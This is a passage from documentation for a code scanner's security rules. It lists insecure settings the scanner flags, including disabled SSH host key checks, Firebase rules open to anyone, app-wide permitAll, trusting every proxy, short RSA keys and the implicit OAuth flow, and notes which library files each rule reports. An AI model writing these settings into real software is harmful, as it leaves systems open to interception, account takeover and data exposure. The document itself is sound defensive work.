These are not reported: origin checks that compare the origin, such as `return allowed[r.Header.Get("Origin")]`; gorilla's default `CheckOrigin`, which compares the origin to the host; Spring's `setAllowedOrigins("*")` in files that only configure CORS, which `insecure-web-config` reads; files whose path names development, local, test, CI, example, sample, or demo code, such as `config/dev.exs`; comment lines; documentation; TypeScript declaration files; minified files; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 16,300 source files of WebSocket libraries and servers, such as ws, Socket.IO, Django Channels, gorilla/websocket, coder/websocket, Centrifuge, Spring, and ActionCable, and the apps in the HTML sanitizer corpus, the rule reports two: melody's default upgrader and gorilla/websocket's deprecated `Upgrade` function, which both accept every origin.

## Password Policies

### `rules.weakPasswordPolicy.enabled`

The `weak-password-policy` rule warns, once per file, about password policies that allow passwords shorter than 8 characters, the least NIST SP 800-63B allows, and about Django's password validators turned off. Short passwords fall quickly to online guessing and to the lists of leaked passwords attackers try first.

| Where | Read |
| --- | --- |
| Django | `AUTH_PASSWORD_VALIDATORS = []`, `MinimumLengthValidator` with `'min_length'` below 8, and django-allauth's `ACCOUNT_PASSWORD_MIN_LENGTH` |
| Python fields | A password field's `min_length=` or `min=`, as pydantic's `Field` and `constr`, marshmallow's `Length`, and WTForms' `Length` take it |
| Ruby | Devise's `config.password_length = 6..128`, `validates :password` with `minimum:` or `in:`, and Rodauth's `password_minimum_length` |
| C# | ASP.NET Core Identity's `RequiredLength` |
| JavaScript, TypeScript | A password key with Joi's, yup's, or zod's `.min(...)`, Mongoose's `minlength` or `minLength`, express-validator's `body("password").isLength({ min })`, and class-validator's `@MinLength` above a password property |
| Java, Kotlin | `@Size(min = ...)` and `@Length(min = ...)` above a password field |
| PHP | Laravel's `"password" => "...|min:6"` and `Password::min(6)` |
| AWS | The IAM account password policy's `minimum_password_length` and `MinimumPasswordLength`, and `minimum_length` and `MinimumLength` in a Cognito password policy |

A password name is `password`, `new_password`, `newPassword`, or `password_confirmation`, with any suffix, but not `current_password` or `oldPassword`, which a change form asks for. Minimums of 0 and 1 are not reported, since a login form checks `.min(1)` only to make the field required.

These are not reported: minimums of 8 or more; lengths of other fields, such as usernames; Django's own `global_settings.py`; files whose path names development, local, test, CI, example, sample, or demo code, such as `settings/dev.py`; comment lines; documentation; TypeScript declaration files; minified files; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 26,500 source files of authentication libraries and the apps that use them, such as Django, django-allauth, Flask-Security, fastapi-users, Devise, Rodauth, Payload, Keystone, Medusa, better-auth, Ghost, Strapi, and Wagtail, the rule reports one: the initializer Devise generates for new apps, which sets `config.password_length = 6..128`.

## Request Size Limits

### `rules.requestSizeLimit.enabled`

The `request-size-limit` rule warns, once per file, about limits on request bodies that a change turns off, or raises to 100 MB or more for parsers that read the whole body into memory. Without a limit, a few large requests can fill the server's memory, or keep a single-threaded server such as Node.js busy parsing, and take the service down for everyone.

| Where | Read |
| --- | --- |
| Node.js | body-parser's and Express's `json`, `urlencoded`, and `text` with a `limit` of `Infinity` or 100 MB or more; koa-body's `jsonLimit`, `formLimit`, and `textLimit`; Fastify's `bodyLimit` of 100 MB or more in bytes; and Multer's, busboy's, and formidable's `fileSize`, `maxFileSize`, `maxTotalFileSize`, and `maxFieldsSize` set to `Infinity` |
| nginx | `client_max_body_size 0`, which turns the check off |
| Django | `DATA_UPLOAD_MAX_MEMORY_SIZE`, `DATA_UPLOAD_MAX_NUMBER_FIELDS`, and `DATA_UPLOAD_MAX_NUMBER_FILES` set to `None` |
| Spring Boot | `spring.servlet.multipart.max-file-size` and `max-request-size`, and Tomcat's `max-http-form-post-size` and `max-swallow-size`, set to `-1` |
| ASP.NET Core | `[DisableRequestSizeLimit]`, `MaxRequestBodySize = null`, and `MultipartBodyLengthLimit`, `ValueLengthLimit`, or `MaxRequestBodySize` set to `long.MaxValue` |
| PHP | `post_max_size = 0` in a `.ini` file or `.htaccess` |

These are not reported: limits under 100 MB, such as the `50mb` Ghost's JSON APIs use, and the defaults; `raw` bodies and upload limits with a size, which upload routes need; limits read from configuration; files whose path names development, local, test, CI, example, sample, or demo code; comment lines; documentation; TypeScript declaration files; minified files; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 26,800 source and configuration files of web frameworks, authentication libraries, and apps such as Ghost, Strapi, Directus, Parse Server, NodeBB, Payload, and Wagtail, the rule reports none.

## Session Lifetimes

### `rules.longSession.enabled`

The `long-session` rule warns, once per file, about sessions and access tokens given a lifetime longer than 30 days. A token or session cookie that is stolen, from a log, a shared computer, a backup, or a cross-site scripting bug, keeps working for as long as it lasts, and a JSON Web Token cannot be revoked before it expires.

| Where | Read |
| --- | --- |
| Node.js | jsonwebtoken's `expiresIn`, in seconds or as text such as `"365d"` or `"1y"`, in files that sign JWTs; jose's `setExpirationTime("1y")`; and a session cookie's `maxAge`, in milliseconds for express-session and cookie-session and in seconds for next-auth and Auth.js |
| Python | Django's `SESSION_COOKIE_AGE`, Flask's `PERMANENT_SESSION_LIFETIME`, Simple JWT's `ACCESS_TOKEN_LIFETIME`, Flask-JWT-Extended's `JWT_ACCESS_TOKEN_EXPIRES`, django-rest-framework-jwt's `JWT_EXPIRATION_DELTA`, and an `"exp"` claim set with `timedelta` in files that call `jwt.encode` |
| Ruby | Rails' session store `expire_after:`, Devise's `config.timeout_in`, and a JWT `exp:` set with `1.year.from_now` |
| Go | A JWT's `ExpiresAt` or `"exp"` set with `time.Now().Add(...)`, and gorilla sessions' `MaxAge` |
| Java, Kotlin | jjwt's `setExpiration` and `expiration` with `new Date(System.currentTimeMillis() + ...)` |

Durations are read as numbers, products such as `60 * 60 * 24 * 365`, text such as `"90d"`, Python's `timedelta(days=90)`, Ruby's `6.months`, and Go's `24 * 365 * time.Hour`. Values read from configuration or a variable are not reported.

Refresh tokens and "remember me" sessions last longer by design, so a line is not reported when it, or a line within 3 of it, mentions refresh, remember, persistent, long-lived, or offline.

The lines are found before redaction, which removes `jwt.sign(` from lines such as `const token = jwt.sign(...)`.

These are not reported: lifetimes of 30 days or less, such as next-auth's default of 30 days; `expiresIn` outside a JWT, such as an S3 presigned URL's; files whose path names development, local, test, CI, example, sample, or demo code; comment lines; documentation; TypeScript declaration files; minified files; source maps; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 26,500 source files of authentication libraries, such as next-auth, better-auth, Lucia, Payload, Medusa, django-allauth, and Devise, and the apps in the other corpora, the rule reports none: the libraries' own defaults are 30 days or less.

## Open Access

### `rules.openAccess.enabled`

The `open-access` rule reports, as high risk, one finding per file that turns authentication off for a whole app, or writes database rules that let anyone read or write. Unlike a public route added on purpose, these settings open everything at once, including routes and tables added later.

| Reported | Read |
| --- | --- |
| Authentication off for every route | Spring Security's `anyRequest().permitAll()`, `requestMatchers("/**").permitAll()` and the `antMatchers` and `mvcMatchers` forms, and `web.ignoring().anyRequest()`; Django REST Framework's `DEFAULT_PERMISSION_CLASSES` with `AllowAny`; Flask-Login's `LOGIN_DISABLED = True`; `skip_before_action :authenticate_user!`, `:require_login`, and similar filters in `ApplicationController` without `only:`, `if:`, or `unless:`; ASP.NET Core's `[AllowAnonymous]` on a controller class and `MapControllers().AllowAnonymous()`; Laravel's `withoutMiddleware("auth")` |
| A database anyone can read or write | Firebase security rules with `allow write` and no condition, or `allow read, write: if true`; Realtime Database rules with `".read": true` or `".write": true`; and Postgres, as Supabase uses it, with `disable row level security` or a policy `for all`, `insert`, `update`, or `delete` with `using (true)` or `with check (true)` |

These are not reported: public routes named one by one, such as `requestMatchers("/login").permitAll()`; `AllowAny` or `[AllowAnonymous]` on a single view or action; filters skipped in other controllers, or with `only:`; rules and policies with a condition, such as `request.auth != null` or `auth.uid() = user_id`; `select` policies with `using (true)`, which public content uses; Python classes named `AllowAnonymous`, as Wagtail's API has; files whose path names development, local, test, CI, example, sample, or demo code; comment lines; documentation; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 8,700 Java, Kotlin, Python, Ruby, C#, PHP, rules, JSON, and SQL files of web frameworks, authentication libraries, and apps such as Wagtail, Django CMS, Zulip, Flask-Login, and Devise, the rule reports none.

## Brute-Force Protection

### `rules.bruteForceProtection.enabled`

The `brute-force-protection` rule warns, once per file, about login rate limits and account lockout that a change turns off, or loosens to 100 or more failed attempts. Without them, an attacker can try password after password against an account, from lists of leaked passwords or by guessing, until one works.

| Where | Read |
| --- | --- |
| Python | django-axes' `AXES_ENABLED = False` and `AXES_FAILURE_LIMIT` of 100 or more, django-ratelimit's `RATELIMIT_ENABLE = False`, and Flask-Limiter's `RATELIMIT_ENABLED = False` and `limiter.enabled = False` |
| Ruby | `Rack::Attack.enabled = false`, and Devise's `config.lock_strategy = :none` and `config.maximum_attempts` of 100 or more |
| C# | ASP.NET Core Identity's `lockoutOnFailure: false`, `Lockout.AllowedForNewUsers = false`, and `MaxFailedAccessAttempts` of 100 or more |
| Node.js | `skip: () => true` in express-rate-limit and express-slow-down options, and NestJS's `@SkipThrottle()` in a file whose name mentions auth, login, sign-in, or session |
| Keycloak | `"bruteForceProtected": false` and a `failureFactor` of 100 or more in a realm export |

ASP.NET Core's Identity scaffolding signs in with `lockoutOnFailure: false` by default, so a login page added from it is reported until lockout is turned on.

These are not reported: limits under 100; limiters that skip only some requests, such as `skip: (req) => req.ip === "127.0.0.1"`; `skip` outside a rate limiter; `@SkipThrottle()` on controllers that are not about logins; libraries reading their own settings, such as django-axes' `getattr(settings, "AXES_ENABLED", True)`; files whose path names development, local, test, CI, example, sample, or demo code, such as `settings/test.py` or Rack::Attack's specs; comment lines; documentation; TypeScript declaration files; minified files; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 27,900 source and configuration files of rate limiting and authentication libraries, such as django-axes, django-ratelimit, Flask-Limiter, django-defender, Rack::Attack, express-rate-limit, express-brute, rate-limiter-flexible, and NestJS's throttler, and the apps in the other corpora, the rule reports none.

## SSH Host Keys

### `rules.sshHostKey.enabled`

The `ssh-host-key` rule warns, once per file, about SSH connections that accept whatever host key the server presents. The host key is how a client knows it reached the real server: without the check, anyone who can intercept the connection, on the network or by spoofing DNS, can pose as the server and read or change what is sent, including passwords, keys, and the code a deploy pushes.

| Where | Read |
| --- | --- |
| OpenSSH | `StrictHostKeyChecking no` or `=no`, and `UserKnownHostsFile /dev/null`, in any file, such as shell scripts, CI workflows, Dockerfiles, Makefiles, and ssh_config |
| Ansible | `host_key_checking = False` and `ANSIBLE_HOST_KEY_CHECKING=False` in `ansible.cfg`, INI, YAML, shell, environment files, and Dockerfiles |
| Python | Paramiko's `AutoAddPolicy()` and `WarningPolicy()`, and asyncssh's `connect(..., known_hosts=None)` |
| Go | `ssh.InsecureIgnoreHostKey()`, and a `HostKeyCallback` that returns `nil` for every key |
| Java, Kotlin | JSch's `"StrictHostKeyChecking", "no"`, sshj's `new PromiscuousVerifier()`, and Apache MINA SSHD's `AcceptAllServerKeyVerifier` |
| Node.js | ssh2's `hostVerifier` that returns `true` |
| Ruby | net-ssh's `verify_host_key: :never` or `false`, and `paranoid: false`, as Capistrano and SSHKit pass them |
| C# | SSH.NET's `CanTrust = true` |

In code, a setting is not reported when a condition comes in the 2 lines before it or opens the block it is in, as when a library turns checking off only behind an option, such as Ansible's `accept_hostkey` and `host_key_checking`. A library call inside a string, such as a deprecation warning that names `verify_host_key: false`, does not count either, though OpenSSH options do, since scripts write them as strings.

These are not reported: `StrictHostKeyChecking yes` and `accept-new`; Paramiko's `RejectPolicy`; Go's `knownhosts.New`; imports and the libraries' own definitions, such as `func InsecureIgnoreHostKey()`; text in Python docstrings; files whose path names development, local, test, CI, example, sample, or demo code, such as `ansible_test`; comment lines; documentation; TypeScript declaration files; minified files; source maps; test files matched by `rules.missingTests.testGlobs`; and fixture directories.

On about 31,500 files of SSH libraries and tools, such as Paramiko, Fabric, asyncssh, Netmiko, ansible-core, ssh2, golang.org/x/crypto, JSch, sshj, net-ssh, SSHKit, and Capistrano, and the apps in the other corpora, the rule reports three: Fabric's `Connection`, which uses `AutoAddPolicy()` by default, Capistrano's Git SSH wrapper, which passes `-o StrictHostKeyChecking=no`, and the `StrictHostKeyChecking=no` constant behind Ansible's `accept_hostkey` option.

## gRPC Without TLS

### `rules.grpcPlaintext.enabled`

The `grpc-plaintext` rule warns, once per file, about gRPC channels and servers set up without TLS to hosts other than localhost. gRPC carries credentials in request metadata, such as bearer tokens and API keys, so without TLS they cross the network in plain text that anyone on the path can read or change, along with the requests and responses.

| Where | Read |
| --- | --- |
| Python | grpcio's `grpc.insecure_channel(...)` and `grpc.aio.insecure_channel(...)`, and `add_insecure_port` on `[::]` or `0.0.0.0` |
| Go | `grpc.WithInsecure()` and `insecure.NewCredentials()` |
| Java, Kotlin, Scala | `usePlaintext()` on a channel builder |
| Node.js | grpc-js's `credentials.createInsecure()`, `ChannelCredentials.createInsecure()`, and `ServerCredentials.createInsecure()` |
| C# | `ChannelCredentials.Insecure` and `ServerCredentials.Insecure` |

Plaintext is reported only when the code chooses it outright. These are not reported:

- **Local targets** within 3 lines: `localhost`, `127.0.0.1`, `::1`, `unix:` sockets, `forAddress("localhost", ...)`, in-process channels, bufconn, constants named `LOCAL_TARGET` or `LOCAL_HOST`, and grpc-js's `channelOverride`.
- **Plaintext as an option:** behind a condition in the 2 lines before or opening the block, including a `switch` case or `default:`; as a fallback, such as `credentials ?? credentials.createInsecure()` or `or grpc.insecure_channel(...)`; or next to a secure channel within 6 lines, such as `secure_channel`, `createSsl`, or `NewTLS`.
- **The libraries' own code:** a call inside the function that defines it, such as grpc-go's `func WithInsecure()`, imports, and a call named inside a string, such as an error message.
- Text in Python docstrings, files whose path names development, local, test, CI, example, sample, demo, benchmark, interop, stubserver, or testutil code, comment lines, documentation, TypeScript declaration files, minified files, source maps, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 31,800 files of gRPC libraries and the clients built on them, such as grpcio, grpc-js, grpc-go, grpc-java, nice-grpc, Temporal, etcd, Milvus, Qdrant, Weaviate, Triton, Dapr, OpenTelemetry's exporters, and Google Cloud Pub/Sub, and the apps in the other corpora, the rule reports two: Dapr's actor runtime, which serves its app channel with `add_insecure_port("[::]:...")`, and grpc-go's profiling command, which dials the address it is given without TLS.

## Error Details

### `rules.errorDetails.enabled`

The `error-details` rule warns, once per file, about stack traces and exception details sent to clients, and about error pages set to show them outside development. Whoever triggers an error then sees file paths, library versions, queries, and sometimes secrets or connection strings, which help them aim the next request.

| Where | Read |
| --- | --- |
| PHP | `display_errors = On` in php.ini, `.user.ini`, `.htaccess`, and PHP-FPM pools, and `ini_set('display_errors', '1')` |
| Spring Boot | `server.error.include-stacktrace` set to `always` or `on-param`, and `server.error.include-exception=true`, in `application` and `bootstrap` properties and YAML |
| ASP.NET and IIS | `<customErrors mode="Off">`, `<httpErrors errorMode="Detailed">`, and `includeExceptionDetailInFaults="true"` in `.config` files, and `IncludeExceptionDetailInFaults`, `IncludeExceptionDetails`, `EnableDetailedErrors`, and `DetailedErrors` set to `true` in C# and `appsettings` files |
| GraphQL | Apollo Server's `includeStacktraceInErrorResponses: true`, `debug: true` next to `ApolloServer` or NestJS's `GraphQLModule`, and GraphQL Yoga's `maskedErrors: false` |
| Responses | `err.stack` sent with Express, Koa, Fastify, Hono, or the Fetch API's `Response`; `traceback.format_exc()` in a Flask, Django, FastAPI, aiohttp, or Tornado response; `printStackTrace` to a servlet's or JSP's writer, and Commons Lang's or Guava's formatted trace in a `ResponseEntity`; Go's `debug.Stack()` written to the response; a Ruby exception's `backtrace` in `render`, `halt`, or Grape's `error!`; PHP's `getTrace()` and `getTraceAsString()` echoed or returned as JSON; and C#'s `StackTrace` or `ex.ToString()` in an action result |

A trace counts as part of a response when it is on the response's line, or when it is a field of the response's object within the 4 lines after the response starts. These are not reported:

- **Details behind an environment check:** a condition that names the environment, such as `NODE_ENV`, `IsDevelopment()`, `DEBUG`, `APP_DEBUG`, `Rails.env`, or `production`, on the line, in the 2 lines before, or opening the block, such as `stack: isProd ? undefined : err.stack`.
- **Traces kept on the server,** such as `logger.error(err.stack)`, and a trace named inside a string.
- Files whose path names development, local, test, CI, example, sample, demo, or debug code, such as `php.ini-development`, `appsettings.Development.json`, `Web.Debug.config`, and Rails' `debug_exceptions.rb`, comment lines, documentation, TypeScript declaration files, minified files, source maps, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 59,200 files of web frameworks and the apps built on them, such as Express, Koa, Fastify, Hono, NestJS, Next.js, Nuxt, Apollo Server, GraphQL Yoga, Strapi, Ghost, Flask, Django, FastAPI, Starlette, Tornado, Rails, Sinatra, Grape, Spring Boot, Spring MVC, Javalin, Micronaut, Gin, Echo, Fiber, and chi, and the apps in the other corpora, the rule reports one: Sails' router for virtual requests, which sends `err.stack` with its 400 responses.

## Weak Key Sizes

### `rules.weakKeySize.enabled`

The `weak-key-size` rule reports, once per file, RSA, DSA, and Diffie-Hellman keys shorter than 2048 bits, and elliptic curves shorter than 224 bits. Anyone who breaks such a key can forge what it signs, such as tokens, certificates, and SSH logins, and read what it encrypts. NIST stopped allowing these sizes in 2013. 512- and 768-bit keys have been broken in public for little money, so they are reported as high; other short keys are a warning.

| Where | Read |
| --- | --- |
| Node.js | `modulusLength` in `generateKeyPair` and WebCrypto's `generateKey`, node-forge's `pki.rsa.generateKeyPair`, node-rsa's `new NodeRSA({ b })`, `keySize` and `keyBitsize` in files that use selfsigned, pem, or node-forge, `createDiffieHellman(bits)`, and `getDiffieHellman('modp1')` and `'modp2'` |
| Python | `key_size` for cryptography's `rsa`, `dsa`, and `dh` generators, PyCryptodome's and Paramiko's `RSA.generate`, `RSAKey.generate`, `DSA.generate`, and `DSSKey.generate`, and curves such as `ec.SECP192R1()` |
| Go | `rsa.GenerateKey` and `rsa.GenerateMultiPrimeKey`, and `dsa.L1024N160` |
| Java, Kotlin, Scala | `initialize(bits)` on an RSA, DSA, or Diffie-Hellman `KeyPairGenerator`, `RSAKeyGenParameterSpec`, and curves in `ECGenParameterSpec` |
| C# | `RSACryptoServiceProvider`, `RSACng`, `RSAOpenSsl`, the DSA classes, `RSA.Create(bits)`, and `KeySize` on an object named for RSA or DSA |
| Ruby and PHP | `OpenSSL::PKey::RSA.new(bits)` and `OpenSSL::PKey::DSA.new(bits)`, and `private_key_bits` |
| Commands | `openssl genrsa`, `gendsa`, `dsaparam`, and `dhparam`, `-newkey rsa:bits`, `rsa_keygen_bits`, `ssh-keygen -b` for RSA and `ssh-keygen -t dsa`, and `keytool -keysize` outside EC, in shell scripts, Dockerfiles, CI workflows, and Makefiles |
| Infrastructure | Terraform's `rsa_bits`, and cert-manager's `size` next to `algorithm: RSA` |

The weak curves are the SEC and NIST curves of 192 bits or fewer, such as `secp192r1` (`prime192v1`, `P-192`), `secp160r1`, `secp112r1`, and `sect163k1`.

These are not reported: sizes of 2048 bits or more, sizes in variables, AES and HMAC key sizes, elliptic curve sizes such as `ssh-keygen -t ecdsa -b 256`, comment lines, documentation, TypeScript declaration files, minified files, files whose path names development, local, test, CI, example, sample, or demo code, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

Test helper packages, such as Go's `acmetest` and `testutil`, are skipped too, and a curve counts only when it makes a key, not when a library lists it among the curves it accepts.

On about 83,000 files of cryptography, certificate, SSH, JWT, and OpenPGP libraries, such as cryptography, PyCryptodome, Paramiko, asyncssh, node-forge, node-rsa, selfsigned, pem, jsrsasign, Bouncy Castle, jjwt, lego, smallstep's crypto, and golang.org/x/crypto, and the apps in the other corpora, the rule reports two, both 1024-bit DSA keys that their protocols require: asyncssh's DSA host and user keys, and Go's Off-the-Record messaging package.

## Client IP Spoofing

### `rules.spoofableClientIp.enabled`

The `spoofable-client-ip` rule warns, once per file, about client addresses taken from the `X-Forwarded-For` header without checking which proxy added them. Each proxy appends the address it saw to the end of the list, so only the entries the app's own proxies added can be trusted; the first entry, and everything before the last trusted proxy, is whatever the client sent. An app that trusts it lets a client pick its own address and get around IP allowlists, rate limits, and account lockouts, or hide in the logs. express-rate-limit reports an `ERR_ERL_PERMISSIVE_TRUST_PROXY` error for `trust proxy` set to `true` for this reason.

| Where | Read |
| --- | --- |
| Express and Fastify | `app.set('trust proxy', true)`, `app.enable('trust proxy')`, and Fastify's `trustProxy: true` |
| Code | The first entry of the header, such as `req.headers['x-forwarded-for'].split(',')[0]`, `strings.Split(r.Header.Get("X-Forwarded-For"), ",")[0]`, `.split(',').first`, or `explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0]`, and the whole header with the socket's address as a fallback, such as `req.headers['x-forwarded-for'] \|\| req.socket.remoteAddress` or `request.headers.get('X-Forwarded-For', request.remote_addr)`, in JavaScript, TypeScript, Python, Go, Java, Kotlin, Ruby, PHP, and C# |
| ASP.NET Core | `KnownNetworks.Clear()`, `KnownIPNetworks.Clear()`, and `KnownProxies.Clear()` on the forwarded headers options |
| Gin | `SetTrustedProxies([]string{"0.0.0.0/0"})` |
| Tomcat and Spring Boot | `internal-proxies` or `trusted-proxies` set to `.*` |
| nginx and Apache | `set_real_ip_from 0.0.0.0/0;` and `RemoteIPTrustedProxy 0.0.0.0/0` |
| Traefik | `forwardedHeaders.insecure=true` in flags and labels, and `insecure: true` under `forwardedHeaders:` |

These are not reported:

- A hop count or the proxies' addresses, such as `app.set('trust proxy', 1)` or `set_real_ip_from 10.0.0.0/8`.
- The last entry, such as `.split(',').pop()`, a header the app sets on a request it forwards, and a header that is only logged.
- A read behind a check that names trusted proxies, such as `if (trustedProxies.includes(req.socket.remoteAddress))`, on the line or in the 2 lines before.
- `trustProxy` in files that do not use Fastify, and `insecure: true` outside `forwardedHeaders:`.
- Files whose path names development, local, test, CI, example, sample, or demo code, comment lines, documentation, TypeScript declaration files, minified files, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

An `else` block counts as guarded by the `if` it belongs to, so an app that trusts every proxy only when an option says so, as Ghost, Keystone, NodeBB, and Apostrophe do, is not reported. A list walked from the right, skipping trusted proxies, as Tornado's `xheaders` does, is not reported either.

On about 86,600 files of web frameworks, rate limiters, IP libraries, static servers, and apps, such as Express, Fastify, Koa, Next.js, Nuxt, Flask, Django, Tornado, Starlette, Gin, Echo, request-ip, proxy-addr, django-ipware, express-rate-limit, Flask-Limiter, Sentry's SDK, Puma, Ghost, and NodeBB, the rule reports nine files, each taking the first entry or the whole header as the client: Sentry's WSGI, ASGI, aiohttp, and Tornado integrations, Puma's access and error logs, Mezzanine's `ip_for_request`, NodeBB's socket addresses, and Flask-Login's session protection identifier.

## Plaintext Credentials

### `rules.plaintextCredentials.enabled`

The `plaintext-credentials` rule warns, once per file, about logins sent over FTP, SMTP, LDAP, and Telnet connections without TLS. The username and password, and everything sent after them, then cross the network in plain text that anyone on the path can read. LDAP binds usually carry a directory account's password, which often signs in to other systems too.

A file is reported when its patch has the client and a login, and no TLS for that protocol anywhere in the patch.

| Protocol | Client and login | TLS that clears it |
| --- | --- | --- |
| FTP | Python's `ftplib.FTP` and `login`, basic-ftp's and node-ftp's `access` or `connect` with a `password`, Commons Net's `FTPClient` and `login`, jlaffaye/ftp's `ftp.Dial` and `Login`, PHP's `ftp_connect` and `ftp_login`, Ruby's `Net::FTP`, and .NET's `FtpWebRequest` with `Credentials` | `FTP_TLS`, `secure: true`, `FTPSClient`, `DialWithExplicitTLS`, `ftp_ssl_connect`, `ssl:`, and `EnableSsl = true` |
| SMTP | Python's `smtplib.SMTP` and `login`, nodemailer's `ignoreTLS: true` with `auth`, JavaMail's `mail.smtp.starttls.enable=false` with `mail.smtp.auth=true`, PHPMailer's `SMTPAutoTLS = false` with `SMTPAuth = true`, and .NET's `EnableSsl = false` with `Credentials` | `starttls()`, `SMTP_SSL`, `mail.smtp.ssl.enable=true`, `starttls.required=true`, and PHPMailer's `SMTPSecure` |
| LDAP | `ldap://` URLs in python-ldap's `initialize`, ldap3's `Server`, ldapjs's and ldapts's `url`, JNDI's `PROVIDER_URL`, go-ldap's `DialURL`, and PHP's `ldap_connect`, and Ruby's `Net::LDAP.new`, with a bind | `start_tls_s()`, `use_ssl=True`, `starttls()`, `StartTlsRequest`, `StartTLS()`, `ldap_start_tls()`, and net-ldap's `encryption` |
| Telnet | Python's `telnetlib.Telnet`, Ruby's `Net::Telnet`, and Commons Net's `TelnetClient`, with a password | None; use SSH |

These are not reported: clients for `localhost`, `127.0.0.1`, or `::1`, such as a local mail relay; clients chosen by a protocol or TLS option, such as Netmiko's `if self.protocol == "telnet":`, in the 2 lines before or opening the block; clients without a login; comment lines; documentation; TypeScript declaration files; minified files; files whose path names development, local, test, CI, example, sample, or demo code; test files matched by `rules.missingTests.testGlobs`; and fixture directories. For Telnet, only the client line is reported, not every line that names a password.

On about 93,600 files of FTP, SMTP, LDAP, and Telnet clients, such as basic-ftp, ftputil, Commons Net, jlaffaye/ftp, net-ftp, nodemailer, emailjs, Flask-Mail, yagmail, aiosmtplib, the Airflow FTP and SMTP providers, ldapjs, ldapts, ldap3, django-auth-ldap, Spring LDAP, go-ldap, net-ldap, devise_ldap_authenticatable, Netmiko, Exscript, scrapli, NAPALM, and Ansible's collections, and the apps in the other corpora, the rule reports one: the `ansible.netcommon.telnet` action, which exists to log in to network devices over Telnet. devise_ldap_authenticatable, which sets `encryption` from its settings, and Netmiko, which opens Telnet only for devices configured for it, are not reported.

## OAuth and OpenID Connect

### `rules.weakOauthFlow.enabled`

The `weak-oauth-flow` rule warns, once per file, about OAuth and OpenID Connect sign-in set up in ways the OAuth security best current practice (RFC 9700) and OAuth 2.1 rule out. An attacker can then steal access tokens or authorization codes, or sign a victim in to the attacker's account through login CSRF.

| Weakness | Read |
| --- | --- |
| The implicit flow, which returns tokens in the URL, where browser history, logs, and the `Referer` header leak them | `response_type` or `responseType` set to `token` or `id_token token`, `response_type=token` in a URL, Keycloak's `implicitFlowEnabled: true`, IdentityServer's `GrantTypes.Implicit` and `AllowAccessTokensViaBrowser = true`, Spring's `authorization-grant-type: implicit`, Azure AD's `oauth2AllowImplicitFlow`, and `grant_types` with `implicit` in client registrations |
| The state check turned off, which stops login CSRF | `state: false` in files that use passport strategies or OAuth clients, OmniAuth's `provider_ignores_state: true`, and next-auth's and Auth.js's `checks: ['none']` |
| PKCE turned off, which stops a stolen authorization code from being redeemed | `pkce`, `usePKCE`, `enablePkce`, or `pkceEnabled` set to `false`, and keycloak-js's `pkceMethod: false`, in files about OAuth, OIDC, Keycloak, Auth0, Okta, or Cognito |
| Redirect URIs that match any address, which send codes and tokens to whoever asks | `redirectUris`, `redirect_uris`, `callbackUrls`, and `post.logout.redirect.uris` with `*`, `/*`, or `https://*` in JSON and YAML exports, and Terraform's `valid_redirect_uris`, `callbacks`, and `allowed_logout_urls` |

These are not reported:

- Libraries that offer each flow and choose one behind a condition, such as keycloak-js's `case 'implicit':`, angular-oauth2-oidc's `if (this.oidc && ...)`, and n8n's `usePkce: false` when the server has no PKCE, on the line, in the 2 lines before, or opening the block.
- A flow defined as a class attribute or typed constant, such as oauthlib's `MobileApplicationClient.response_type` and zitadel/oidc's `ResponseTypeIDToken`, and allowed values in code, such as pyoidc's `grant_types` list.
- Python docstrings, comment lines, documentation, lockfiles and `package.json`, TypeScript declaration files, minified files, files whose path names development, local, test, CI, example, sample, or demo code, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 103,400 files of OAuth and OpenID Connect libraries and the apps in the other corpora, such as passport's strategies, openid-client, oidc-client-ts, angular-oauth2-oidc, Auth0's, Okta's, and MSAL's SDKs, keycloak-js, simple-oauth2, Auth.js, next-auth, oauthlib, requests-oauthlib, Authlib, social-auth, mozilla-django-oidc, django-oauth-toolkit, Flask-Dance, OmniAuth's strategies, Doorkeeper, golang.org/x/oauth2, go-oidc, zitadel/oidc, fosite, and n8n, the rule reports three files: next-auth's Salesforce provider, in its source and its build, which sets `checks: ["none"]`, and pm2's command-line login, which asks for `response_type=token`.

## Static Root Exposure

### `rules.staticRootExposure.enabled`

The `static-root-exposure` rule warns, once per file, about static file handlers that serve the project's own folder instead of a folder of public files. Anyone can then download the source code, `.env` files and other settings with their secrets, and the `.git` folder, from which the whole history and every secret ever committed can be rebuilt. Scanners request `/.env` and `/.git/config` on every site they find.

| Framework | Read |
| --- | --- |
| Node.js | `express.static`, serve-static's `serveStatic`, koa-static, and sirv given `__dirname`, `process.cwd()`, `'.'`, `'..'`, or `path.join(__dirname)` with nothing or `'..'` after it, and `root:` set to one of these in files that use `@fastify/static`, koa-static, or `@nestjs/serve-static` |
| Python | Flask's `static_folder`, Starlette's and FastAPI's `StaticFiles(directory=...)`, Django's static view `document_root`, and aiohttp's `add_static`, set to `'.'`, `''`, `os.getcwd()`, the file's own folder, `BASE_DIR`, or `Path(__file__).parent` |
| Go | `http.FileServer(http.Dir("."))` and `http.Dir("..")`, and Gin's, Echo's, and Fiber's `Static` and `StaticFS` with `"."`, `"./"`, or `".."` |
| Ruby | Sinatra's `set :public_folder, __dir__`, `File.dirname(__FILE__)`, or `'.'` |
| Spring Boot | `spring.web.resources.static-locations` with `classpath:/`, which holds `application.properties`, or `file:./` |

These are not reported:

- Public folders by their full path, such as `express.static(path.join(__dirname, 'public'))`, `http.Dir("./public")`, or `classpath:/static/`.
- `root` options in files that do not use a static file package.
- Folders served only in development, behind an environment check such as `if (process.env.NODE_ENV === 'development')` in the 2 lines before.
- Comment lines, documentation, TypeScript declaration files, minified files, files whose path names development, local, test, CI, example, sample, or demo code, such as `dev-server.js`, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

